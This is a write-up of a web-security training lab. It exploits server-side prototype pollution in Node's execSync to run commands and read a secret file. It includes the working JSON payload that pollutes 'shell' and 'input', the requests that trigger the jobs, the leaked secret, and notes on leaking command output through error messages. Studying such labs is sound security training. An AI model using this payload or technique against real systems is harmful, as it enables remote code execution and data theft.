# Lab 10 — Exfiltrating sensitive data via server-side prototype pollution

- **Lab Name:** Exfiltrating sensitive data via server-side prototype pollution
- **Vulnerability Type:** Server-side Prototype Pollution → RCE (`shell`/`input`) → Data Exfiltration
- **Difficulty:** Practitioner
- **Status:** SOLVED 28 Nov 2026 (banner-verified)
- **Instance:** https://0abb0056032fe364809d8f3900d900b1.web-security-academy.net/
- **Secret (lab answer):** `k1hZNwm6eGbXtChRJWNr01j5WBNIvBAe`

## Solution

Log in as `wiener:peter` (JSON body — see Lab 6). In this lab wiener is
already an admin, so no `isAdmin` pollution is needed.

The maintenance jobs run `execSync()` with options read from the prototype.
Pollute the `shell` and `input` options so the spawned process runs our
command through `ex` (vim in Ex mode, which reads commands from stdin):

```json
POST /my-account/change-address
{
  "address_line_1": "Wiener HQ",
  "address_line_2": "One Wiener Way",
  "city": "Wienerville",
  "postcode": "BU1 1RP",
  "country": "UK",
  "sessionId": "<sessionId>",
  "__proto__": {
    "shell": "ex",
    "input": ":! cat /home/carlos/secret >&2\n"
  }
}
```

Then trigger the maintenance jobs (JSON POST — see Lab 9):

```json
POST /admin/jobs
{"csrf": "<token from /admin>", "sessionId": "<sessionId>",
 "tasks": ["db-cleanup", "fs-cleanup"]}
```

The jobs fail, but the error message leaks the command output:

```json
{"results":[
 {"name":"db-cleanup","success":false,
  "error":{"code":1,"message":"Command failed: od -An -N1 -i /dev/random\nk1hZNwm6eGbXtChRJWNr01j5WBNIvBAe"}},
 ...]}
```

Submit the secret as the answer:

```
POST /submitSolution
answer=k1hZNwm6eGbXtChRJWNr01j5WBNIvBAe
→ {"correct":true}
```

The "Congratulations, you solved the lab!" banner appears.

## Key findings

1. **`vim` does not work here, `ex` does.** With `shell: "vim"` the job
   failed with `Vim: Warning: Output is not to a terminal / Input is not
   from a terminal` and the `:!` command never ran. `ex` (vim's Ex mode)
   reads the `:!` command from stdin non-interactively and executes it.
2. **The lab server cannot resolve the exploit-server hostname.**
   `curl https://exploit-<id>.exploit-server.net/...` from inside the lab
   fails with `curl: (6) Could not resolve host` — so the usual
   Collaborator/exploit-server exfiltration channel is dead from the lab
   server's network. (The official solution uses Burp Collaborator,
   which the lab network can reach; no Collaborator was available here.)
3. **The error message is the exfil channel.** The jobs response includes
   the failed command's **stderr**. `cat` output goes to stdout and is
   lost — but `cat /home/carlos/secret >&2` redirects it to stderr, and
   the secret appears verbatim in the error message. No external
   exfiltration host is needed at all.

## Practical Explanation

`child_process.execSync(cmd, options)` runs `cmd` in `options.shell`
(default `/bin/sh`) and writes `options.input` to the child's stdin.
Polluting both lets an attacker replace the intended command with an
editor (`ex`) that executes an arbitrary shell command from stdin. When
the child fails, Node's error carries the child's stderr — and anything the
attacker redirected to stderr (here, the secret file) comes back in the
HTTP response.

## Lessons Learned

- When the intended exfil host is unreachable from the target, look for
  an in-band channel first — error messages that echo command output are
  a classic one.
- `>&2` (stdout → stderr) is the difference between output that is
  captured in an error and output that is silently discarded.
- `ex` is the non-interactive face of vim: wherever `vim` fails for lack
  of a terminal, `ex` usually works.
- Server-side pollution persists in the Node process — the polluted
  `shell`/`input` stay live until the server restarts, so each new
  pollution overwrites the previous one.
